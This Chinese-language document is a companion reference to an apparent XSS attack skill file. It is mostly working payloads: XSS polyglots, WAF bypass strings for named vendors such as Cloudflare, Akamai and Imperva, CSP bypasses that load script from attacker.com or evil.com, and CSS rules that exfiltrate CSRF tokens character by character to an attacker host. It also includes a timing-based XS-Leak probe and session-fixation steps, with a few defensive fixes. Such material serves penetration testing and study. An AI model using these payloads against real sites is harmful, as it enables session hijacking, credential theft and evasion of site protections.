# XSS — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含更多攻击场景、CVE 案例研究与防御绕过技术。
## 1. CVE 案例：Django 调试页面 XSS（CVE-2017-12794）

Django 的调试错误页面会显示未转义的异常信息。当发生 `UNIQUE` 约束冲突时，重复的值会被原样显示：

**攻击流程**：
1. 注册用户名：`<script>alert(1)</script>`
2. 用同一用户名再次尝试注册
3. Django 抛出携带重复键值的 `IntegrityError`
4. 调试页面渲染：`duplicate key value violates unique constraint... (<script>alert(1)</script>)`
5. 脚本在调试页面上下文中执行

**条件**：生产环境开启 `DEBUG=True`（在配置错误的部署中很常见）。
## 2. UTF-7 XSS（历史遗留）

当页面未指定 charset 且 Internet Explorer 自动检测编码时：

```text
+/v8 +ADw-script+AD4-alert(1)+ADw-/script+AD4-
```

IE 会把 `+ADw-` 按 UTF-7 编码解释为 `<`。要使其生效，服务器必须未设置 `Content-Type: text/html; charset=utf-8`。

**现代相关性**：罕见，但在使用 IE 兼容模式的遗留内网应用中仍能发现。
## 3. HttpOnly 绕过策略

`HttpOnly` 阻止 `document.cookie` 读取会话 cookie，但 XSS 仍然可以：

| 技术 | 工作原理 |
|---|---|
| **用浏览器做代理** | XSS 代表受害者发送已认证请求（带凭据的 XMLHttpRequest/fetch）— 无需窃取 cookie |
| **通过 XSS 做 CSRF** | 从 DOM 读取 CSRF token → 执行改变状态的操作 |
| **键盘记录** | 在受害者输入时捕获凭据 |
| **会话骑乘** | 通过注入的 JS 浏览应用，从响应中提取数据 |
| **TRACE 方法** | 历史手法：`TRACE` 会在响应体中回显 cookie（现代服务器已禁用） |

**关键认识**：HttpOnly 并不能阻止 XSS 利用 — 它只是专门阻止 cookie 窃取。攻击者通过代理请求可以做受害者能做的一切。
## 4. XS-Leaks（跨站泄漏）场景

XS-Leaks 不读取跨源页面内容，而是利用侧信道推断信息：

### 基于时序的搜索预言机

```javascript
async function probe(query) {
    const start = performance.now();
    const img = new Image();
    img.src = `https://target.com/search?q=${query}&_=${Date.now()}`;
    await new Promise(r => { img.onload = img.onerror = r; });
    return performance.now() - start;
}

// 若搜索 "admin_secret" 耗时 200ms，而 "nonexistent" 耗时 50ms
// → "admin_secret" 有结果 → 信息泄漏
```

### 放大技术

- 使用会返回大量结果的搜索查询 → 可测量的时序差异
- 结合慢速后端操作（正则搜索、数据库全表扫描）
- Frame 计数：`window.length` 可暴露跨源页面上的 iframe 数量

### 防御

```
Cache-Control: no-store
```

通过缓存与未缓存的响应时间差来消除时序预言机。另外：不要使用可预测的资源名（例如 `/users/alice/avatar.png`）。
## 5. 通过 XSS 实现会话固定

当应用在登录后不重新生成会话 ID 时：

**攻击流程**：
1. 攻击者获取一个有效（未认证）的会话 ID
2. 攻击者强制受害者浏览器使用该会话 ID：
   ```
   https://target.com/setcookie.php?PHPSESSID=attacker_known_value
   ```
3. 受害者登录 — 预先设置的会话 ID 现在变为已认证
4. 攻击者使用同一会话 ID → 以受害者身份通过认证

**XSS 变体**：在受害者登录之前，通过存储型 XSS 注入 `document.cookie = "PHPSESSID=FIXED_VALUE"`。

**修复**：认证之后调用 `session_regenerate_id(true)`。
## 6. DOM Clobbering

当 CSP 阻止内联脚本但允许具名 HTML 元素时：

```html
<form id="x"><output id="y">payload</output></form>
<!-- 此时 document.x.y.value === "payload" -->
<!-- 若应用代码执行：element.innerHTML = document.x.y.value → XSS -->
```

当应用信任由元素 ID/name 派生的 DOM 属性时很有用。
## 7. XSS 多语境载荷

```javascript
// 0xsobky universal:
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

// s0md3v:
-->'"/></sCript><svG x=">" onload=(co\u006efirm)``>

// brutelogic:
JavaScript://%250Aalert?.(1)//'/*\'/*"/*\"/*`/*\`/*%26LT;LT;*/prompt()//

// Polyglot for multiple contexts:
'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouse
over=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><script>alert(1)</script>
```## 8. 按厂商划分的 WAF 绕过

### Cloudflare

```html
<svg onload=prompt``>
<!-- 使用 onnull、onrandom（未知事件处理器会放行） -->
<img src=x onnull=alert(1)>
<!-- 实体编码： -->
<a href="j&#97;v&#97;scr&#105;pt:alert(1)">click</a>
<!-- javascript: 协议中的制表符/换行 -->
<a href="java
script:alert(1)">click</a>
```

### Akamai

```html
</script><base href="javascript:/a]/-alert(1)//">
<dETAILS open oNtoggle=alert(1)>
<!-- 变形： -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

### Incapsula (Imperva)

```html
<!-- 基于 jQuery 的绕过： -->
<script>$.globalEval("al"+"ert(1)")</script>
<!-- object 中的 Data URI： -->
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
```

### WordFence (WordPress)

```html
<!-- 对 javascript: 做实体编码 -->
<a href="javas&#99;ript:alert(1)">click</a>
<!-- Unicode 转义： -->
<img src=x onerror="&#x61;lert(1)">
```

### Fortiweb

```html
<!-- Unicode 标签绕过： -->
\u003e\u003cscript\u003ealert(1)\u003c/script\u003e
```## 9. CSP 绕过技术

### 常见 CSP 绕过

```
# 若允许 'unsafe-inline' → 标准 XSS 即可生效

# 若 script-src 包含带 JSONP 的 CDN：
<script src="https://allowed-cdn.com/jsonp?callback=alert(1)//"></script>

# 若 script-src 包含 'self' 且可上传文件：
上传 JS 文件 → <script src="/uploads/evil.js"></script>

# 若未限制 base-uri：
<base href="https://attacker.com/">
<script src="/js/app.js"></script>  <!-- 从 attacker.com 加载 -->

# 若 script-src 允许 data: 协议：
<script src="data:text/javascript,alert(1)"></script>

# 若使用了 strict-dynamic 但没有 nonce：
<script>document.createElement('script').src='//evil.com/x.js'</script>
```

### 用 DOM Clobbering 绕过 CSP

```html
<!-- 覆盖 CSP-nonce 脚本所使用的变量 -->
<a id="config" href="javascript:alert(1)">
<form id="config"><input name="url" value="javascript:alert(1)"></form>

<!-- 多级覆盖：x.y.value -->
<a id=x><a id=x name=y href="javascript:alert(1)">
<!-- document.getElementById('x') 返回 HTMLCollection -->
<!-- x.y.href = "javascript:alert(1)" -->

<!-- 用 cid: 协议绕过 DomPurify -->
<a id=x href="cid:alert(1)">
<!-- 某些净化器会放行 cid: 协议 -->

<!-- 通过 iframe 做三层深度覆盖 -->
<iframe name=x srcdoc="<a id=y><a id=y name=z href='javascript:alert(1)'>">
<!-- 访问：x.y.z.href -->
```## 10. CSS 注入数据外带

当你只能注入 CSS 而无法注入 JavaScript 时（在 CSP `style-src 'unsafe-inline'` 下很常见）：

### 属性选择器暴力枚举

```css
/* 逐字符提取 CSRF token 或输入值： */
input[name="csrf"][value^="a"] { background: url(https://attacker.com/?token=a); }
input[name="csrf"][value^="b"] { background: url(https://attacker.com/?token=b); }
/* ... 对每个字符依次尝试 ... */
input[name="csrf"][value^="ab"] { background: url(https://attacker.com/?token=ab); }
/* 服务器收到回调，从而得知匹配上的 token 前缀 */
```

### @font-face + unicode-range 侧信道

```css
/* 检测文本节点中的特定字符： */
@font-face { font-family: probe; src: url(https://attacker.com/?char=A); unicode-range: U+0041; }
@font-face { font-family: probe; src: url(https://attacker.com/?char=B); unicode-range: U+0042; }
/* 作用于目标元素： */
.secret-text { font-family: probe; }
/* 浏览器只会为文本中真正出现的字符加载字体 */
```

### 连字宽度侧信道

```css
/* 制作自定义字体，使特定字符序列具有不同宽度 */
/* 用 CSS 检测元素宽度变化 → 推断文本内容 */
/* 更复杂，但适用于属性选择器无法触及的文本节点 */
```

### 顺序 import 串链

```css
/* 用 @import 链做多轮提取： */
@import url(https://attacker.com/round1.css);
/* 服务器根据第一轮结果返回带下一字符选择器的 CSS */
/* 每一轮都缩小 token 的取值范围 */
```
